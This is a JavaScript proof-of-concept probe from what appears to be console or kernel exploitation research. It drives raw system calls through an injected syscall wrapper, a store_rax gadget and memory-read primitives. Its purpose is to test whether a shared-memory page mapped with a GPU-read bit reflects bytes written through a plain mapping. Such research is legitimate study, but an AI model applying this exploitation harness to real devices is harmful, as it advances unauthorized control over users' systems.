// p918 -- control: does the READ through the GPU-bit page show bytes written through a plain mapping of the same shm object? (bench hex0x42424242, 2026-12-16)
//
// WHY: p917 (VERDICT 289, 291, 292; 3/3) measured that a READ of a MAP_PRIVATE shm page mapped
// PROT_READ|PROT_GPU_READ returns and the process survives, where a WRITE ends it (2n 31/31,
// 2o 22/22). The value read was 0x0 in all three runs. That is consistent with a fresh shm
// page and equally consistent with a reader that returned nothing. A fresh page cannot tell
// the two apart; a page that holds a known value can.
//
// THE CONTROL. The same shm object, mapped twice:
//   W = mmap(0, 0x4000, PROT_READ|PROT_WRITE=3, MAP_SHARED, shmfd, 0)   a plain mapping.
//       findings/FINDINGS.md:1159-1160 and DEVICE_WINDOW_14_10.md (1514a): writable, readback
//       matches, writes propagate between mappings of one object. Measured from the loader.
//   P = mmap(0, 0x4000, 0x11, MAP_PRIVATE, shmfd, 0)                    the GPU-bit page (2m, 2n, 2o, 2p).
// Write a sentinel through W with store_rax. Read it back through W (proves the write landed).
// Then read P through the harness reader, the same read p917 made.
//
//   W readback = sentinel, P read = sentinel   the GPU-bit page shows the object's bytes: the
//                                              p917 read is REAL and sees the same page
//   W readback = sentinel, P read = 0          P is a private copy that was never populated, or a
//                                              different page: the read is real but shows nothing
//   W readback != sentinel                     the plain write did not land: VOID, no conclusion on P
//   process ends at the P read                 P is lethal on read too here; p917's result did not
//                                              hold with W present. Capture ends at the GR_CALL
// The P read is the LAST thing in its round, no catch, no verdict after it (as p917).
//
//   r0  mmap scratch; r1 paint "/dev/gc"; r2 readback, open; r3 shm_open; r4 ftruncate;
//   r5  mmap P (0x11, MAP_PRIVATE)   [beacon first]
//   r6  mmap W (3, MAP_SHARED)       [after P: p917's exact order, then the plain mapping]
//   r7  store_rax SENTINEL -> W+0x1000 ; getpid
//   r8  read W+0x1000 back (harness reader on a PLAIN page: safe)
//   r9  announce and MAKE THE P READ. Nothing after it in this round.
//   r10 summary (only if the P read returned)
// Re-assignable globals.
function gc_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 11;

  if (!globalThis.GC) {
    globalThis.GC = {
      MMAP: 477, OPEN: 5, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, MAP_SHARED: 1, MAP_PRIVATE: 2, MAP_ANON: 0x1000, O_RDWR: 2,
      page: 0, P: 'na', W: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_P: 'na', e_W: 'na', wGot: null, pGot: null,
    };
    const K = globalThis.GC;
    K.PATH = '/dev/gc';
    K.SENT = 0x5a5a5a5a5a5a5a5an;
  }
  const K = globalThis.GC;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GC');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr, label) => {
    const b = read_memory(Number(addr), 8, label);
    let q = 0n;
    for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
    return q;
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GC_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|shmfd=' + K.shmfd + '|errno_shm=' + code(K.shmfd, K.e_shm) +
      '|ftruncate=' + K.ftr + '|errno_ftr=' + code(K.ftr, K.e_ftr) +
      '|P=' + hx(K.P) + '|errno_P=' + code(K.P, K.e_P) +
      '|W=' + hx(K.W) + '|errno_W=' + code(K.W, K.e_W) +
      '|W_readback=' + (K.wGot === null ? 'none' : '0x' + K.wGot.toString(16)) +
      '|P_read=' + (K.pGot === null ? 'none' : '0x' + K.pGot.toString(16)) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GC_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GC_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page, 'GC_PATH');
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('GC_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GC_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GC_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GC_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GC_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GC_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GC_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('GC_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GC_R4', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else {
        beacon('GC_CALL', 'op=mmap_shared_rw|fd=' + K.shmfd + '|prot=3|MAP_SHARED|len=0x4000');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_W, K.MAP_SHARED, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.W = s64(P[1]); K.e_W = errnoAt(P[2]);
      beacon('GC_R5', 'W=' + hx(K.W) + '|errno=' + code(K.W, K.e_W) + '|done=1');
      flush_beacons();
      if (K.W === -1) { finish('plain_mmap_refused'); plan = getpid(); }
      else {
        // the plain write, through the mapping FINDINGS.md:1159-1160 measured writable
        beacon('GC_CALL', 'op=store_sentinel|addr=' + hx(K.W + 0x1000) + '|val=0x' + K.SENT.toString(16) + '|via=plain_MAP_SHARED');
        flush_beacons();
        plan = [store(K.SENT, K.W + 0x1000), getpid()[0]];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.wGot = readQ(K.W + 0x1000, 'GC_W');
      const landed = (K.wGot === K.SENT);
      beacon('GC_R6', 'W_readback=0x' + K.wGot.toString(16) + '|landed=' + (landed ? 1 : 0) + '|done=1');
      flush_beacons();
      if (!landed) { finish('VOID_plain_write_did_not_land'); plan = getpid(); }
      else {
        // THE P READ. Last thing this round does; no catch; the verdict is in the next round.
        beacon('GC_CALL', 'op=read_P|addr=' + hx(K.P + 0x1000) + '|len=8|warn=first_touch_of_gpu_page_BY_READ');
        flush_beacons();
        K.pGot = readQ(K.P + 0x1000, 'GC_P');
        plan = getpid();
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      const sent = (K.pGot === K.SENT);
      beacon('GC_R7', 'P_read=0x' + K.pGot.toString(16) + '|matches_sentinel=' + (sent ? 1 : 0) + '|done=1');
      flush_beacons();
      finish(sent ? 'GPU_PAGE_SHOWS_OBJECT_BYTES' : 'GPU_PAGE_READS_ZERO_NOT_OBJECT');
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gc_done() {
  return (globalThis.POC_ROUND || 0) >= 9 || (globalThis.GC && globalThis.GC.done === true);
}

var poc_run = gc_run;
var poc_done = gc_done;
